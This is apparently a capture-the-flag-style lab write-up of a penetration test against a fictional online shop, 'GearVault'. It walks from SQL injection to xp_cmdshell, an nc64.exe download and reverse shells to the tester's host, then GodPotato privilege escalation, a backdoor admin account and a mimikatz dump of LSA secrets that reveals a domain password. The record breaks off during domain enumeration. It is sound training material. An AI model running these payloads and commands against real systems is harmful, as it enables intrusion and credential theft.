![](Pasted%20image%2020261203172148.png)

# Objective
You have been hired to conduct a penetration test against GearVault - a small outdoor and camping retailer that runs its business almost entirely through a single online shop. GearVault operates on a tight budget with a lean, part-time IT function and no dedicated security staff.

Your team learned through social engineering that admins log directly into the Domain Controller and keep their tools and maintenance scripts on it (C:\IT), and run scheduled jobs (such as nightly directory backups) from the same machine.

Your task is to start from the web shop and assess whether an attacker can gain a foothold... move laterally through the network... and eventually escalate privileges to Domain Admin.

The client has provided you with VPN access to their network, but no credentials.

# Enumeration

The lab page gives me the open ports for both hosts

## Web server
```python
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ssl/ms-wbt-server
```

## DC
```python
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn 
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
3269/tcp  open  tcpwrapped
3389/tcp  open  ssl/ms-wbt-server
5985/tcp  open  http
9389/tcp  open  mc-nmf
49664/tcp open  msrpc
49666/tcp open  msrpc
49671/tcp open  msrpc
49674/tcp open  msrpc
49675/tcp open  msrpc
49676/tcp open  ncacn_http
49699/tcp open  msrpc
49711/tcp open  msrpc
49714/tcp open  msrpc
```

From the lab description it tells me to start from the webserver and then move laterally to the DC

# HTTP (80) (Web)

![](Pasted%20image%2020261203172720.png)

Navigating to the IP shows me the domain name

![](Pasted%20image%2020261203173104.png)

There is a few different html pages here, also another subdomain `shop.gearvault.local`

Also going to `http://gearvault.local` redirects to `www`

![](Pasted%20image%2020261203173539.png)

The team page could hold some potential users

```python
markus brandt
lena brandt
sofia keller
daniel fischer
```

I have run these names through username anarchy to generate some potential users, after attempting to validate them with kerbrute none of them are valid on the domain

![](Pasted%20image%2020261203174638.png)

Looking at the contact page i find an interesting bit of info `b.brown` is a web admin!

```python
❯❯❯ nxc smb dc01.gearvault.local -u b.brown -p '' -k
SMB         dc01.gearvault.local 445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         dc01.gearvault.local 445    DC01             [-] gearvault.local\b.brown: KDC_ERR_PREAUTH_FAILED
```

This is a valid domain user, i can tell from the kerberos error

This also gives me a username format

```python
❯❯❯ nxc smb dc01.gearvault.local -u a.carter -p '' -k
SMB         dc01.gearvault.local 445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         dc01.gearvault.local 445    DC01             [-] gearvault.local\a.carter: KDC_ERR_PREAUTH_FAILED
```

The other name mentioned is also a valid user!

However there isnt actually contact functionality on this page

At this point ill move into testing `shop` subdomain

![](Pasted%20image%2020261203175055.png)

This page has much more functionality

![](Pasted%20image%2020261203175329.png)

![](Pasted%20image%2020261203175337.png)

The categories are being passed into a URL parameter

![](Pasted%20image%2020261203175822.png)

It may be vulnerable to SQLi

Ill grab the request from my proxy and place it in a file

# SQL injection -> RCE -> Reverse Shell

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch

[17:59:49] [INFO] GET parameter 'search' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
GET parameter 'search' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 49 HTTP(s) requests:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: search=tents%' AND 5902=5902 AND 'eszF%'='eszF

    Type: error-based
    Title: Microsoft SQL Server/Sybase AND error-based - WHERE or HAVING clause (IN)
    Payload: search=tents%' AND 3335 IN (SELECT (CHAR(113)+CHAR(106)+CHAR(98)+CHAR(98)+CHAR(113)+(SELECT (CASE WHEN (3335=3335) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(120)+CHAR(112)+CHAR(98)+CHAR(113))) AND 'VOgg%'='VOgg

    Type: stacked queries
    Title: Microsoft SQL Server/Sybase stacked queries (comment)
    Payload: search=tents%';WAITFOR DELAY '0:0:5'--

    Type: time-based blind
    Title: Microsoft SQL Server/Sybase time-based blind (IF - comment)
    Payload: search=tents%' WAITFOR DELAY '0:0:5'--

    Type: UNION query
    Title: Generic UNION query (NULL) - 6 columns
    Payload: search=tents%' UNION ALL SELECT NULL,NULL,NULL,NULL,CHAR(113)+CHAR(106)+CHAR(98)+CHAR(98)+CHAR(113)+CHAR(79)+CHAR(114)+CHAR(82)+CHAR(88)+CHAR(90)+CHAR(107)+CHAR(78)+CHAR(74)+CHAR(103)+CHAR(86)+CHAR(108)+CHAR(111)+CHAR(72)+CHAR(72)+CHAR(97)+CHAR(75)+CHAR(65)+CHAR(116)+CHAR(104)+CHAR(120)+CHAR(122)+CHAR(113)+CHAR(100)+CHAR(112)+CHAR(101)+CHAR(97)+CHAR(68)+CHAR(67)+CHAR(83)+CHAR(103)+CHAR(104)+CHAR(97)+CHAR(68)+CHAR(104)+CHAR(87)+CHAR(117)+CHAR(103)+CHAR(86)+CHAR(104)+CHAR(106)+CHAR(113)+CHAR(120)+CHAR(112)+CHAR(98)+CHAR(113),NULL-- GuPn
---
[17:59:49] [INFO] testing Microsoft SQL Server

[17:59:49] [INFO] fetching database names
available databases [5]:
[*] GearVaultShop
[*] master
[*] model
[*] msdb
[*] tempdb
```

It is vulnerable to SQL injection

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch -D GearVaultShop --tables

[18:02:27] [INFO] fetching tables for database: GearVaultShop
Database: GearVaultShop
[3 tables]
+-----------+
| customers |
| orders    |
| products  |
+-----------+
```

Ill select the non default DB and dump the tables

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch -D GearVaultShop -T customers --dump

[18:03:45] [WARNING] no clear password(s) found                                                                                                                                                                                    
Database: GearVaultShop
Table: customers
[2 entries]
+----+-------+------+-------------------+-------------+---------+-------------+--------------+------------------------+------------------------------------------------------------------+
| Id | Zip   | City | Email             | Street      | Country | FullName    | Username     | CreatedAt              | PasswordHash                                                     |
+----+-------+------+-------------------+-------------+---------+-------------+--------------+------------------------+------------------------------------------------------------------+
| 3  | 24103 | Kiel | andreajung@gmx.de | Ahornweg 18 | Germany | Andrea Jung | andreajung74 | Oct 11 2026 \xa01:39PM | 5b669647d597e68d9d3693cc7cf0de6f29b22434c0d3f94af80782ba45cc703e |
| 3  | 24103 | Kiel | andreajung@gmx.de | Ahornweg 18 | Germany | Andrea Jung | andreajung74 | Oct 11 2026  1:39PM    | 5b669647d597e68d9d3693cc7cf0de6f29b22434c0d3f94af80782ba45cc703e |
+----+-------+------+-------------------+-------------+---------+-------------+--------------+------------------------+------------------------------------------------------------------+
```

I can then dump the customers table

This is the same hash value, so ill attempt to crack it!

I dont think this hash will be helpful anyways since this is from a customers table

After looking around i dont think there is anything in this database, i think the next step will be interacting with my current permissions

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch --os-shell 

[18:14:23] [INFO] testing Microsoft SQL Server
[18:14:23] [INFO] confirming Microsoft SQL Server
[18:14:24] [INFO] the back-end DBMS is Microsoft SQL Server
web server operating system: Windows 2016 or 10 or 2019 or 2022 or 11
web application technology: ASP.NET, ASP.NET 4.0.30319, Microsoft IIS 10.0
back-end DBMS: Microsoft SQL Server 2022
[18:14:24] [INFO] fetching database names
available databases [5]:
[*] GearVaultShop
[*] master
[*] model
[*] msdb
[*] tempdb

[18:14:24] [INFO] testing if current user is DBA
[18:14:24] [WARNING] functionality requested probably does not work because the current session user is not a database administrator. You can try to use option '--dbms-cred' to execute statements as a DBA user if you were able to extract and crack a DBA password by any mean
[18:14:24] [INFO] checking if xp_cmdshell extended procedure is available, please wait..
xp_cmdshell extended procedure does not seem to be available. Do you want sqlmap to try to re-enable it? [Y/n] Y
[18:14:24] [WARNING] xp_cmdshell re-enabling failed
[18:14:24] [INFO] creating xp_cmdshell with sp_OACreate
[18:14:25] [WARNING] xp_cmdshell creation failed, probably because sp_OACreate is disabled
[18:14:25] [CRITICAL] unable to proceed without xp_cmdshell
[18:14:25] [WARNING] HTTP error codes detected during run:
500 (Internal Server Error) - 38 times

[*] ending @ 18:14:25 /2026-12-03/
```

As seen here i cannot exploit `xp_cmdshell` to get RCE

At this point ill need to switch to manual exploitation since this is as far as mssql goes

```python
❯❯❯ sqlmap -r request.txt --level=4 --risk=3 --flush-session --dbs --batch -D GearVaultShop -T products --dump
```

From this command i can see what the page is actually pulling from, there is 6 columns in the DB so ill got from there

![](Pasted%20image%2020261203183259.png)

As seen here i can use the 6 columns to start to form a valid query

![](Pasted%20image%2020261203183350.png)

As seen here i can use column 2 to run some queries to enumerate further

https://hacktricks.wiki/en/network-services-pentesting/pentesting-mssql-microsoft-sql-server/index.html

![](Pasted%20image%2020261203183444.png)

As seen here i am running as `shop_svc`

![](Pasted%20image%2020261203190004.png)

Going through hacktricks and trying a few things i see i am a db owner

```python
' UNION SELECT '1',CAST(IS_ROLEMEMBER('db_owner') AS VARCHAR(10)),'3','4','5','6' -- -
```

The next step is to figure out which DB i am `TRUSTWORTHY` on

![](Pasted%20image%2020261203190832.png)

The full output is cut off but i can use the source code

![](Pasted%20image%2020261203190901.png)

This shows me `TRUSTWORTHY` is on in both `GearVaultShop` and `msdb`

```python
' UNION SELECT '1',(SELECT name+':'+CAST(is_trustworthy_on AS VARCHAR(1))+',' FROM sys.databases FOR XML PATH('')),'3','4','5','6' -- -
```

I now need to get the owners of these databases that have the trustworthy bit set

![](Pasted%20image%2020261203191843.png)

Ill then check the roles and get the owner of those databases i am trustworthy on

Both are owned by `sa` which is good news, this means this is a vector to get RCE

So to try and exploit this ill attempt to use stacked queries

```python
' ; WAITFOR DELAY '0:0:5' -- -
```

Running the query above gave me a five second delay confirming that stacked queries do work here, i can use this to get RCE and drop the union select statements

![](Pasted%20image%2020261204190555.png)

```python
'; EXEC('CREATE PROCEDURE sp_elevate WITH EXECUTE AS OWNER AS BEGIN EXEC sp_addsrvrolemember ''shop_svc'',''sysadmin'' END'); EXEC sp_elevate; -- -
```

Now i will wrap the procedure creation in `EXEC` to set the `shop_svc` account to a sysadmin

![](Pasted%20image%2020261204190733.png)

```python
' UNION SELECT '1',CAST(IS_SRVROLEMEMBER('sysadmin') AS VARCHAR(10)),'3','4','5','6' -- -
```

And now ill confirm it worked and as shown by the `1` i am now a sysadmin

Now i can move on and enable `xp_cmdshell` and get RCE

![](Pasted%20image%2020261204190911.png)

```python
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; -- -
```

Now i can enable `xp_cmdshell`

![](Pasted%20image%2020261204193807.png)

```python
'; EXECUTE AS LOGIN = 'sa'; EXEC xp_cmdshell 'powershell -c wget http://192.168.211.2/nc64.exe -o C:\ProgramData\nc64.exe'; -- -
```

Ill then run the query to download nc from my server 

https://github.com/int0x33/nc.exe/blob/master/nc64.exe

```python
❯❯❯ rlwrap nc -lnvp 1337
listening on [any] 1337 ...
```

Ill then set a listener

```python
'; EXECUTE AS LOGIN = 'sa'; EXEC xp_cmdshell 'powershell -c C:\ProgramData\nc64.exe -e cmd 192.168.211.2 1337'; -- -
```

Then using powershell and the absolute path ill send a bind shell

![](Pasted%20image%2020261204195428.png)

I now have a shell as `nt service\mssqlserver`

# Administrator on web server

![](Pasted%20image%2020261204195628.png)

This user has SeImpersonate so i can use my a potato attack to get administrator on this server

https://github.com/BeichenDream/GodPotato/releases

```python
PS C:\ProgramData> wget http://192.168.211.2/GodPotato-NET4.exe -o GodPotato-NET4.exe
```

Using a webserver on my machine ill transfer it to a writable dir

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'whoami'
.\GodPotato-NET4.exe -cmd 'whoami'
[*] CombaseModule: 0x140735906840576
[*] DispatchTable: 0x140735909560856
[*] UseProtseqFunction: 0x140735908620336
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\f620191d-ff8d-4407-b44b-68f5b80ee815\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00000802-1328-ffff-b8c0-279dbb675e23
[*] DCOM obj OXID: 0x9521b1ad059f0ae4
[*] DCOM obj OID: 0x82b4bda743132f5e
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1000 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4764
nt authority\system
PS C:\ProgramData> 
```

I now have code execution as `nt authority\system`

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'net user ethan Password123! /add'
.\GodPotato-NET4.exe -cmd 'net user ethan Password123! /add'
[*] CombaseModule: 0x140735906840576
[*] DispatchTable: 0x140735909560856
[*] UseProtseqFunction: 0x140735908620336
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\67ade214-b4ee-4773-9495-bfa5daf18447\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000c402-0e68-ffff-1c25-ecc54d4e70b0
[*] DCOM obj OXID: 0xed5dfcfa2a4c7c61
[*] DCOM obj OID: 0x9ad2d1d6e5a17c12
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1000 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3884
The command completed successfully.

PS C:\ProgramData>
```

Ill start by adding a new user

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'net localgroup Administrators ethan /add'
.\GodPotato-NET4.exe -cmd 'net localgroup Administrators ethan /add'
[*] CombaseModule: 0x140735906840576
[*] DispatchTable: 0x140735909560856
[*] UseProtseqFunction: 0x140735908620336
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\ceeb7691-d03e-4350-8ca6-c80e92965383\pipe\epmapper
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00008002-0b6c-ffff-718f-3a06f9cc9f19
[*] DCOM obj OXID: 0x7c5532129bf8314c
[*] DCOM obj OID: 0xddaefe222025ed98
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1000 Token:0x732  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 4200
The command completed successfully.

PS C:\ProgramData>
```

Then add that new user to the administrators group

![](Pasted%20image%2020261204201712.png)

Then ill get a session through RDP and i can get the user flag stored on the administrators desktop

![](Pasted%20image%2020261204201819.png)

# Dumping LSA using local admin

To do this ill use code execution as SYSTEM, so ill get a rev shell as SYSTEM using the netcat install on there already

```python
❯❯❯ rlwrap nc -lnvp 1338           
listening on [any] 1338 ...
```

So to start ill open another listener

```python
PS C:\ProgramData> .\GodPotato-NET4.exe -cmd 'powershell -c C:\ProgramData\nc64.exe -e powershell 192.168.211.2 1338'
.\GodPotato-NET4.exe -cmd 'powershell -c C:\ProgramData\nc64.exe -e powershell 192.168.211.2 1338'
[*] CombaseModule: 0x140708276994048
[*] DispatchTable: 0x140708279714328
[*] UseProtseqFunction: 0x140708278773808
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\cceeac64-884c-4129-83dc-90426912f9d3\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000e802-0548-ffff-ab92-b33729fe8fbe
[*] DCOM obj OXID: 0x3bcd8553ff34b813
[*] DCOM obj OID: 0x68422903aa4ace72
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 1004 Token:0x588  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 6552
```

Then ill send the connection using godpotato to make sure the shell runs as SYSTEM

```python
❯❯❯ rlwrap nc -lnvp 1338
listening on [any] 1338 ...
connect to [192.168.211.2] from (UNKNOWN) [10.0.0.5] 52052
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\ProgramData> whoami
whoami
nt authority\system
PS C:\ProgramData>
```

I now have a shell as SYSTEM

Then ill just transfer mimikatz over 

https://github.com/gentilkiwi/mimikatz

```python
PS C:\ProgramData> .\mimikatz.exe "privilege::debug" "lsadump::secrets" "exit"
.\mimikatz.exe "privilege::debug" "lsadump::secrets" "exit"

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz(commandline) # privilege::debug
ERROR kuhl_m_privilege_simple ; RtlAdjustPrivilege (20) c0000061

mimikatz(commandline) # lsadump::secrets
Domain : SHOP-WEB01
SysKey : 41bd4fde10b11add34b663cd88c663a2

Local name : SHOP-WEB01 ( S-1-5-21-26834175-2247050468-428124340 )
Domain name : GEARVAULT ( S-1-5-21-3200346375-2594283208-3089663343 )
Domain FQDN : gearvault.local

Policy subsystem is : 1.20
LSA Key(s) : 1, default {d7c26e7d-94f5-307a-3303-c5b37a61a826}
  [00] {d7c26e7d-94f5-307a-3303-c5b37a61a826} 16c55c1ad24e19885118cf22cfb7ee6c4aa8a1f9a2f8b9a6a0ea16c029ad0383

Secret  : $MACHINE.ACC
cur/text: knoYns"C=<K> mDA.i:\U$e21Vb))e9,;(ED4`kv:gC7gx@uvkD"6A_'i:-c8\xf)pwJDtR.HX<s3s&&7;Nq.Sn<:MNh8Hn9uUQ/`)[A\fj3&U&86s:qu"-u
    NTLM:2e91ef67ddb92cc37fef72cd3a514f99
    SHA1:33aaff911c741a32d9f8cbb3480deb1fca936c15
old/text: knoYns"C=<K> mDA.i:\U$e21Vb))e9,;(ED4`kv:gC7gx@uvkD"6A_'i:-c8\xf)pwJDtR.HX<s3s&&7;Nq.Sn<:MNh8Hn9uUQ/`)[A\fj3&U&86s:qu"-u
    NTLM:2e91ef67ddb92cc37fef72cd3a514f99
    SHA1:33aaff911c741a32d9f8cbb3480deb1fca936c15

Secret  : DefaultPassword
cur/text: BrowN!!!2026

Secret  : DPAPI_SYSTEM
cur/hex : 01 00 00 00 8f d7 98 da db ec e5 14 c1 68 ee 84 8f a7 03 3d 7b 62 4b cd 00 ac 7d 20 02 23 78 64 b9 3d 7c c2 4c 96 97 2f 8d 33 e5 3e 
    full: 8fd798dadbece514c168ee848fa7033d7b624bcd00ac7d2002237864b93d7cc24c96972f8d33e53e
    m/u : 8fd798dadbece514c168ee848fa7033d7b624bcd / 00ac7d2002237864b93d7cc24c96972f8d33e53e
old/hex : 01 00 00 00 b3 86 c5 50 bf 30 03 f5 86 e8 1a 45 53 a6 2e 9f 11 62 7b ba fb f4 d5 87 22 2a 13 1a 5b f0 5b 26 a3 b4 f6 79 76 42 97 c4 
    full: b386c550bf3003f586e81a4553a62e9f11627bbafbf4d587222a131a5bf05b26a3b4f679764297c4
    m/u : b386c550bf3003f586e81a4553a62e9f11627bba / fbf4d587222a131a5bf05b26a3b4f679764297c4

Secret  : M$MachineBoundCertificate
cur/hex : 76 00 00 00 01 00 00 00 03 03 00 00 03 03 00 00 00 00 00 00 17 00 00 00 64 00 00 00 01 00 00 00 01 01 00 00 01 00 00 00 4f 03 5e f2 2b e3 d1 4b 91 30 c4 79 46 6e 78 19 10 af 65 98 ea cd 01 07 83 15 ee 23 94 3a d4 b8 91 7d e4 7b ff c2 bf dc 05 a7 88 99 b3 a0 3d 82 01 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 01 00 00 00 88 02 00 00 4c 73 61 49 73 6f 41 73 79 6d 6d 65 74 72 69 63 4b 65 79 42 6c 6f 62 b9 0e 0c cc 8d 92 b0 f2 d5 25 6d 85 0c e2 3e 74 61 64 7c 27 23 03 58 27 ae ef bc 72 eb 33 b4 13 bb 5b 80 63 bc da b6 c9 82 c1 b4 74 8b ff 4f 1b bd d0 1a 96 df ab 7e a4 fd 3c 62 13 7c ef f1 a7 22 d4 13 38 8c f5 80 de 8d ca 89 cd f6 9e a7 c2 a6 9b 78 c3 55 e5 92 86 5f e6 2c 49 c5 5f f5 48 a2 56 88 6e ca 85 3a f6 f7 6c 4a 54 a9 77 84 b4 f8 a1 1e cf a9 da c7 62 9d 28 7e 70 0e 04 11 25 1e 67 eb 6b 47 eb 12 8e 53 62 68 e5 fc 19 a8 22 8d 69 d7 37 b8 2b ff ac 18 b5 74 2e 14 5f 22 ae e2 c0 da f4 c4 ed 6f 28 a7 e5 af 83 35 ae 37 96 71 7a a8 c4 ab 19 94 fa ee 04 3d 06 b8 67 70 57 06 d0 70 10 07 44 ce 62 6e e1 3d 1d ff de c9 f3 36 31 c0 b4 59 6c 7e 58 99 fa 65 25 22 cd 99 d3 dc c0 de 9f cd b1 d9 9c 2d d1 2e f2 91 cf cb 99 c8 0e 56 33 ec e3 be ea 82 7a 2f df 54 dc 7a a6 e1 b5 5c 88 c8 6c 26 d1 69 80 30 aa d6 43 bd c5 18 65 78 ad bc 09 86 b6 59 68 a6 3b 1f 04 82 9f 1b 27 8a bd 68 ba d4 51 08 52 73 6f 33 d2 39 0f be 63 22 7e 27 1d 78 0b 32 b5 16 32 2e 53 b9 33 b6 4b cc ba a7 58 41 d9 ad 56 6e 3f fe 6a 6c e0 36 81 76 a9 63 8e 55 72 50 fa 2f 73 04 12 eb 86 02 85 eb 42 18 ff a9 ea ce 25 ff 01 4d b5 e3 1d c9 3b 63 86 a0 19 0f 47 c1 e9 8a b8 4b dd 50 38 fd 09 44 75 0f 7a 50 fa b0 b0 27 b2 2f f0 47 89 f4 b5 26 e6 03 7b b6 e7 2a 1d 9c d8 8a d0 27 47 0a 67 09 c8 f6 81 19 ec 40 ac c3 78 72 21 50 32 aa 68 29 51 1e e8 59 ba a9 65 a4 41 98 57 ea fc 0e 87 0e 26 7c 40 f0 e8 ee 57 2d 08 04 8a 33 13 8c ab 32 d3 e9 46 74 28 3e 6b 34 20 69 df 13 14 85 81 f5 d0 bb 8b b1 b8 4f 26 4c a1 49 c7 03 4c ee a7 a6 75 06 87 81 21 68 98 60 90 64 b6 48 5a ba 0d 71 52 cd 0e 1d 2d c9 22 76 bb 2a df 0c 62 35 57 59 ba a9 a1 63 44 dc 22 99 28 76 19 f1 22 0a ab 33 07 9b 6b 2e c8 61 53 29 f1 31 d5 cf 0d 82 57 9c 00 24 e5 89 d3 d7 52 89 42 cb ed d1 e2 99 00 dd ea 8a 13 b0 80 d7 b1 ff 9d e0 87 74 b5 31 56 d3 ef 90 28 57 a6 67 d8 a0 51 54 21 3c c9 72 f0 38 d1 3b 95 4e ef bb 7e cd f6 95 35 df b4 b3 41 03 17 e1 ef 3d 3e d8 da 8d 08 4c b0 15 5b 30 5c 9d 79 d9 f8 fb 4a 20 00 00 00 01 00 00 00 af 02 00 00 30 82 02 ab 30 82 01 93 a0 03 02 01 02 02 01 01 30 0d 06 09 2a 86 48 86 f7 0d 01 01 0b 05 00 30 18 31 16 30 14 06 03 55 04 03 0c 0d 43 4e 3d 53 48 4f 50 2d 57 45 42 30 31 30 20 17 0d 32 36 31 30 30 38 31 33 35 36 33 38 5a 18 0f 32 31 32 36 30 39 31 34 31 33 35 36 33 38 5a 30 18 31 16 30 14 06 03 55 04 03 0c 0d 43 4e 3d 53 48 4f 50 2d 57 45 42 30 31 30 82 01 22 30 0d 06 09 2a 86 48 86 f7 0d 01 01 01 05 00 03 82 01 0f 00 30 82 01 0a 02 82 01 01 00 d8 0e 13 e6 4b 4e d4 7b 91 ea 0d 56 29 fd 07 ba 77 4b 60 50 ce 85 d9 21 37 7e 17 4c d0 89 a8 12 4b a4 0f c3 f8 03 aa 4a 71 f7 84 1a a6 49 53 34 73 13 07 35 54 0e 09 7a 9a bf 3a d2 3a 17 88 4f 35 76 d4 9d 34 63 23 1a c0 17 85 4a 53 0a 90 31 16 7d 40 db 15 5e 12 a2 04 18 3d d0 69 29 c9 80 f8 7e bc ef 1f b1 80 d3 b2 35 0f 28 20 a0 ba 16 a3 bb d6 b4 99 a6 63 cb a8 f9 92 0b 40 10 50 c8 1f 83 ae b8 c3 2a 14 aa f2 7a 74 c0 34 25 3d d8 ce 68 d5 8f bd ba ff b2 c0 78 f8 1f bb 35 40 93 a4 d1 2f ef e4 af 3f 7d 4d bc 28 d4 4c d2 46 c3 f2 c3 6d 8f 82 4b be 4f b6 ca 88 6b fd 0e 0f 12 5b 1e cb 1b b6 41 9c 54 2b c3 d3 d6 a2 cd d9 d8 d4 e7 c1 5f 84 37 30 f9 05 f9 21 30 21 ab 95 50 07 32 50 e0 92 85 81 73 76 fd f9 c7 1c 4d 16 85 be 28 f3 c7 21 f6 95 5f 59 55 79 8a 75 9a ea e9 02 03 01 00 01 30 0d 06 09 2a 86 48 86 f7 0d 01 01 0b 05 00 03 82 01 01 00 d6 0b 89 9f 49 0e ad ab d4 54 f1 12 83 50 28 f1 91 a3 45 f0 cf 65 5b 98 f8 5a 3b 26 33 7c df 19 43 e8 0a ec 7f 29 90 4f 6d 63 54 61 7b a1 c2 8f cd 22 f3 76 1e 66 44 1e de 65 96 70 b0 50 cb 26 ff 90 61 02 20 32 b0 42 40 e6 2f 67 1f 0b 34 f6 01 9b ca 6b 01 7a 0c 88 39 fc 6f c2 10 66 b0 ba c4 28 02 5a 1c 61 06 01 4a bc ab c1 91 52 8a f9 ac 3f 35 67 91 33 c7 d7 b2 6f 3b fe f7 26 39 38 97 db f3 8b 89 e6 63 9e 48 f2 ae a5 e1 a7 6b ab 78 b8 c8 42 98 e5 f8 8d 1f 34 7c 33 2e 33 f1 0c 30 11 6e 62 81 53 96 a4 0e fa a6 84 1e 78 07 e5 d0 d6 7e da 0e 4b 38 45 59 82 c1 8c 2f 4d fd d1 f1 29 b5 cc 88 51 bc c6 91 f7 20 44 cf 3f 1d 2a 08 11 b5 9c 56 79 a6 5a b4 40 14 c5 2d 71 1d 3c 06 6c 48 1b 4f c6 a0 49 2d 9c e3 f0 fb 66 e8 9a 4c 14 b4 b7 61 6a 33 a4 a8 86 17 e8 82 9d 13 f8 

Secret  : NL$KM
cur/hex : d6 f9 1e be 20 95 21 6a 88 22 1f 5c 92 ce 2c 8a bb cf 2c 38 59 53 a4 3a ef a0 03 da ea a5 a8 cf 0e 6f 91 92 02 3e 5b 45 40 e2 c7 a8 d5 da 8b 11 6d 77 6b 5f 3f 78 48 12 0f bf a8 ce 06 c2 c6 7c 
old/hex : d6 f9 1e be 20 95 21 6a 88 22 1f 5c 92 ce 2c 8a bb cf 2c 38 59 53 a4 3a ef a0 03 da ea a5 a8 cf 0e 6f 91 92 02 3e 5b 45 40 e2 c7 a8 d5 da 8b 11 6d 77 6b 5f 3f 78 48 12 0f bf a8 ce 06 c2 c6 7c 

mimikatz(commandline) # exit
Bye!
PS C:\ProgramData> 
```

Ill then dump LSA

```python
BrowN!!!2026
```

There is a user `b.brown` on the webserver, if this is stored in memory this password will be for that user

# Compromising `b.brown`

```python
❯❯❯ nxc smb dc01.gearvault.local -u b.brown -p 'BrowN!!!2026' 
SMB         10.0.0.4        445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:gearvault.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.0.4        445    DC01             [+] gearvault.local\b.brown:BrowN!!!2026 
```

This user is now compromised!

# Domain enumeration as `b.brown`

```python
❯❯❯ nxc smb dc01.gearvault.local -u b.brown -p 'BrowN!!!2026' --rid-brute 20000 | grep SidTypeUser | cut -d '\' -f 2 | cut -d ' ' -f 1 | tee users.txt
Administrator
Guest
